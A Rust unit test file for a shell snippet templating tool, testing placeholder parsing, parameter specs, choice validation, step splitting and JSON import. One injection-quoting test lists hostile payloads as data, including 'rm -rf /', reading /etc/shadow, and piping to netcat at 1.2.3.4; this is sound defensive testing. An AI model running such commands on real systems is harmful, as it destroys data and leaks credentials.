use super::*;
use crate::models::SnippetParam;
use std::collections::HashMap;

fn make_snippet(body: &str, params: Vec<SnippetParam>, risk: SnippetRisk) -> Snippet {
    Snippet::new(
        "test-snippet".to_string(),
        body.to_string(),
        Some("test description".to_string()),
        params,
        vec!["ops".to_string()],
        risk,
    )
}

fn param(name: &str, default: Option<&str>, required: bool, raw: bool) -> SnippetParam {
    SnippetParam {
        name: name.to_string(),
        description: None,
        default: default.map(str::to_string),
        required,
        choices: Vec::new(),
        raw,
    }
}

#[test]
fn extract_placeholders_deduplicates_in_order_and_allows_single_braces() {
    let body = "awk '{print $1}' /var/log/{{file}} && grep {{pattern}} /var/log/{{file}} ${HOME}";
    let names = extract_placeholders(body).unwrap();
    assert_eq!(names, vec!["file", "pattern"]);
}

#[test]
fn extract_placeholders_accepts_underscores_and_hyphens() {
    let names = extract_placeholders("echo {{_a1}} {{foo-bar_2}}").unwrap();
    assert_eq!(names, vec!["_a1", "foo-bar_2"]);
}

#[test]
fn extract_placeholders_rejects_unbalanced_and_invalid_names() {
    let bad_cases = [
        "echo {{unclosed",
        "echo {{unclosed}",
        "echo stray}}",
        "echo {{}}",
        "echo {{1starts_with_digit}}",
        "echo {{-starts_with_dash}}",
        "echo {{has space}}",
        "echo {{bad$char}}",
        "echo {{a{{b}}}}",
        "echo {{{nested}}}",
        "echo {{ok}} }}",
    ];
    for body in bad_cases {
        assert!(
            extract_placeholders(body).is_err(),
            "expected error for template: {body}"
        );
    }
}

#[test]
fn render_snippet_quotes_shell_injection_payloads() {
    let snippet = make_snippet(
        "journalctl -u {{service}} --grep {{pattern}}",
        vec![
            param("service", None, true, false),
            param("pattern", None, true, false),
        ],
        SnippetRisk::Readonly,
    );

    let attacks = [
        ("$(rm -rf /)", "'$(rm -rf /)'"),
        ("; cat /etc/shadow", "'; cat /etc/shadow'"),
        ("`whoami`", "'`whoami`'"),
        ("foo'bar", r"'foo'\''bar'"),
        ("line1\nrm -rf /", "'line1\nrm -rf /'"),
        (
            "a && b || c | nc 1.2.3.4 9999",
            "'a && b || c | nc 1.2.3.4 9999'",
        ),
    ];

    for (payload, expected_quoted) in attacks {
        let mut supplied = HashMap::new();
        supplied.insert("service".to_string(), "nginx".to_string());
        supplied.insert("pattern".to_string(), payload.to_string());

        let rendered = render_snippet(&snippet, &supplied).unwrap();
        assert_eq!(
            rendered.command,
            format!("journalctl -u 'nginx' --grep {expected_quoted}")
        );
        assert!(rendered.raw_params_used.is_empty());
        assert_eq!(rendered.steps.len(), 1);
        assert_eq!(rendered.steps[0], rendered.command);
    }
}

#[test]
fn render_snippet_rejects_nul_byte() {
    let snippet = make_snippet("echo {{msg}}", vec![], SnippetRisk::Readonly);
    let mut supplied = HashMap::new();
    supplied.insert("msg".to_string(), "hello\0world".to_string());
    assert!(render_snippet(&snippet, &supplied).is_err());
}

#[test]
fn render_snippet_tracks_raw_opt_out_and_skips_quoting() {
    let snippet = make_snippet(
        "ls {{flags}} {{path}} && echo {{flags}}",
        vec![
            param("flags", Some("-la --color=never"), false, true),
            param("path", Some("/var/log"), false, false),
        ],
        SnippetRisk::Readonly,
    );

    let rendered = render_snippet(&snippet, &HashMap::new()).unwrap();
    assert_eq!(
        rendered.command,
        "ls -la --color=never '/var/log' && echo -la --color=never"
    );
    // Deduplicated even though {{flags}} appeared twice.
    assert_eq!(rendered.raw_params_used, vec!["flags"]);
    assert_eq!(rendered.risk, SnippetRisk::Readonly);
}

#[test]
fn render_snippet_missing_required_param_fails() {
    let snippet = make_snippet(
        "systemctl restart {{service}}",
        vec![param("service", None, true, false)],
        SnippetRisk::Mutating,
    );
    let err = render_snippet(&snippet, &HashMap::new()).unwrap_err();
    assert!(err.to_string().contains("service"));
}

#[test]
fn render_snippet_optional_param_without_default_substitutes_empty_quoted() {
    let snippet = make_snippet(
        "echo {{msg}}",
        vec![param("msg", None, false, false)],
        SnippetRisk::Readonly,
    );
    let rendered = render_snippet(&snippet, &HashMap::new()).unwrap();
    assert_eq!(rendered.command, "echo ''");
}

#[test]
fn validate_and_render_enforce_choices() {
    let mut bad_default = param("env", Some("qa"), false, false);
    bad_default.choices = vec!["staging".to_string(), "prod".to_string()];
    let snippet_bad = make_snippet("deploy {{env}}", vec![bad_default], SnippetRisk::Mutating);
    assert!(validate_snippet(&snippet_bad).is_err());

    let mut good_param = param("env", Some("staging"), false, false);
    good_param.choices = vec!["staging".to_string(), "prod".to_string()];
    let snippet = make_snippet("deploy {{env}}", vec![good_param], SnippetRisk::Mutating);
    validate_snippet(&snippet).unwrap();

    let rendered_default = render_snippet(&snippet, &HashMap::new()).unwrap();
    assert_eq!(rendered_default.command, "deploy 'staging'");

    let mut invalid_supplied = HashMap::new();
    invalid_supplied.insert("env".to_string(), "dev".to_string());
    assert!(render_snippet(&snippet, &invalid_supplied).is_err());
}

#[test]
fn multi_step_splitting_preserves_continuations_and_ignores_comments_and_param_newlines() {
    let body = "\
# Step 1: validate config
nginx -t

# Step 2: reload service
systemctl reload {{service}}
echo \\
  {{note}}
";
    let snippet = make_snippet(
        body,
        vec![
            param("service", None, true, false),
            param("note", None, true, false),
        ],
        SnippetRisk::Mutating,
    );
    let mut supplied = HashMap::new();
    supplied.insert("service".to_string(), "nginx".to_string());
    supplied.insert("note".to_string(), "line-a\nline-b".to_string());

    let rendered = render_snippet(&snippet, &supplied).unwrap();
    assert_eq!(rendered.steps.len(), 3);
    assert_eq!(rendered.steps[0], "nginx -t");
    assert_eq!(rendered.steps[1], "systemctl reload 'nginx'");
    assert_eq!(rendered.steps[2], "echo \n  'line-a\nline-b'");
}

#[test]
fn validate_snippet_rejects_empty_or_comment_only() {
    let empty_name = Snippet::new(
        "   ".to_string(),
        "uptime".to_string(),
        None,
        vec![],
        vec![],
        SnippetRisk::Readonly,
    );
    assert!(validate_snippet(&empty_name).is_err());

    let comment_only = make_snippet("# just a comment\n   \n", vec![], SnippetRisk::Readonly);
    assert!(validate_snippet(&comment_only).is_err());
}

#[test]
fn parse_param_spec_handles_all_forms() {
    let p1 = parse_param_spec("service").unwrap();
    assert_eq!(p1.name, "service");
    assert_eq!(p1.default, None);
    assert!(p1.required);
    assert!(!p1.raw);

    let p2 = parse_param_spec("lines:100").unwrap();
    assert_eq!(p2.name, "lines");
    assert_eq!(p2.default.as_deref(), Some("100"));
    assert!(!p2.required);
    assert!(!p2.raw);

    let p3 = parse_param_spec("url:http://127.0.0.1:8080").unwrap();
    assert_eq!(p3.default.as_deref(), Some("http://127.0.0.1:8080"));
    assert!(!p3.raw);

    let p4 = parse_param_spec("flags:raw").unwrap();
    assert_eq!(p4.default, None);
    assert!(p4.required);
    assert!(p4.raw);

    let p5 = parse_param_spec("flags::raw").unwrap();
    assert_eq!(p5.default, None);
    assert!(p5.required);
    assert!(p5.raw);

    let p6 = parse_param_spec("flags:-la:raw").unwrap();
    assert_eq!(p6.default.as_deref(), Some("-la"));
    assert!(!p6.required);
    assert!(p6.raw);

    assert!(parse_param_spec("123bad").is_err());
}

#[test]
fn export_and_import_json_round_trip_and_validation() {
    let s1 = make_snippet("df -h", vec![], SnippetRisk::Readonly);
    let mut s2 = make_snippet(
        "systemctl restart {{svc}}",
        vec![param("svc", Some("nginx"), false, false)],
        SnippetRisk::Mutating,
    );
    s2.name = "restart-svc".to_string();

    let json = export_snippets_json(&[s1.clone(), s2.clone()]).unwrap();
    let imported = import_snippets_json(&json).unwrap();
    assert_eq!(imported.len(), 2);
    assert_eq!(imported[0].name, s1.name);
    assert_eq!(imported[1].name, s2.name);
    assert_eq!(imported[1].params, s2.params);

    // Minimal hand-written JSON array also imports cleanly.
    let minimal = r#"[{"name":"uptime","body":"uptime"}]"#;
    let from_array = import_snippets_json(minimal).unwrap();
    assert_eq!(from_array.len(), 1);
    assert_eq!(from_array[0].name, "uptime");
    assert_eq!(from_array[0].risk, SnippetRisk::Readonly);

    // Invalid placeholder in import is rejected.
    let bad_tpl = r#"[{"name":"broken","body":"echo {{unclosed"}]"#;
    assert!(import_snippets_json(bad_tpl).is_err());

    // Unsupported version is rejected.
    let bad_ver = r#"{"version":99,"snippets":[]}"#;
    assert!(import_snippets_json(bad_ver).is_err());

    // Duplicate names in same file are rejected.
    let dup = r#"[{"name":"dup","body":"uptime"},{"name":"dup","body":"df -h"}]"#;
    assert!(import_snippets_json(dup).is_err());
}
